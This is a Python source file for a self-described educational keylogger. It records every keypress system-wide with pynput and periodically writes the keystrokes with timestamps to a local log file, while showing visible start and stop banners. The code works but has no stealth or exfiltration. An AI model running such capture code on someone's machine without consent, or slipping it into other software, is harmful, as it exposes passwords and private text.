
from pynput import keyboard
from datetime import datetime
import os
import threading
import time
import signal
import sys

LOG_FILE = "keystroke_log.txt"
LOG_INTERVAL = 10

class EducationalKeylogger:
    def __init__(self):
        self.log_buffer = []
        self.start_time = None
        self.running = False
        self.listener = None
        signal.signal(signal.SIGINT, self._signal_handler)
    
    def _signal_handler(self, sig, frame):
        self.stop()
        sys.exit(0)
        
    def get_timestamp(self):
        return datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    def on_press(self, key):
        if not self.running:
            return False
        
        try:
            key_char = key.char
            self.log_buffer.append(key_char)
        except AttributeError:
            special_keys = {
                keyboard.Key.space: ' [SPACE] ',
                keyboard.Key.enter: ' [ENTER]\n',
                keyboard.Key.tab: ' [TAB] ',
                keyboard.Key.backspace: ' [BACKSPACE] ',
                keyboard.Key.shift: '',
                keyboard.Key.shift_r: '',
                keyboard.Key.ctrl_l: ' [CTRL] ',
                keyboard.Key.ctrl_r: ' [CTRL] ',
                keyboard.Key.alt_l: ' [ALT] ',
                keyboard.Key.alt_r: ' [ALT] ',
                keyboard.Key.caps_lock: ' [CAPSLOCK] ',
                keyboard.Key.esc: ' [ESC] ',
                keyboard.Key.delete: ' [DELETE] ',
            }
            key_str = special_keys.get(key, f' [{key}] ')
            if key_str:
                self.log_buffer.append(key_str)
    
    def write_log(self):
        if self.log_buffer:
            with open(LOG_FILE, 'a', encoding='utf-8') as f:
                timestamp = self.get_timestamp()
                content = ''.join(self.log_buffer)
                f.write(f"[{timestamp}] {content}")
            self.log_buffer = []
    
    def periodic_write(self):
        while self.running:
            time.sleep(LOG_INTERVAL)
            self.write_log()
    
    def start(self):
        print("=" * 60)
        print("=" * 60)
        print(f"\n[*] Keylogger started at {self.get_timestamp()}")
        print(f"[*] Logging to: {os.path.abspath(LOG_FILE)}")
        print("\n[!] Press CTRL+C to stop")
        print("-" * 60)
        
        self.running = True
        self.start_time = time.time()
        
        with open(LOG_FILE, 'a', encoding='utf-8') as f:
            f.write(f"\n{'='*50}\n")
            f.write(f"Session Started: {self.get_timestamp()}\n")
            f.write(f"{'='*50}\n")
        
        write_thread = threading.Thread(target=self.periodic_write, daemon=True)
        write_thread.start()
        
        self.listener = keyboard.Listener(on_press=self.on_press)
        self.listener.start()
        
        try:
            while self.running:
                time.sleep(0.1)
        except KeyboardInterrupt:
            self.stop()
    
    def stop(self):
        self.running = False
        self.write_log()
        
        with open(LOG_FILE, 'a', encoding='utf-8') as f:
            f.write(f"\n{'='*50}\n")
            f.write(f"Session Ended: {self.get_timestamp()}\n")
            f.write(f"{'='*50}\n\n")
        
        if self.listener:
            self.listener.stop()
        
        print("\n" + "-" * 60)
        print(f"\n[*] Keylogger stopped at {self.get_timestamp()}")
        print(f"[*] Log saved to: {os.path.abspath(LOG_FILE)}")
        print("\n[!] Review the log file to see captured keystrokes")


if __name__ == "__main__":
    keylogger = EducationalKeylogger()
    keylogger.start()
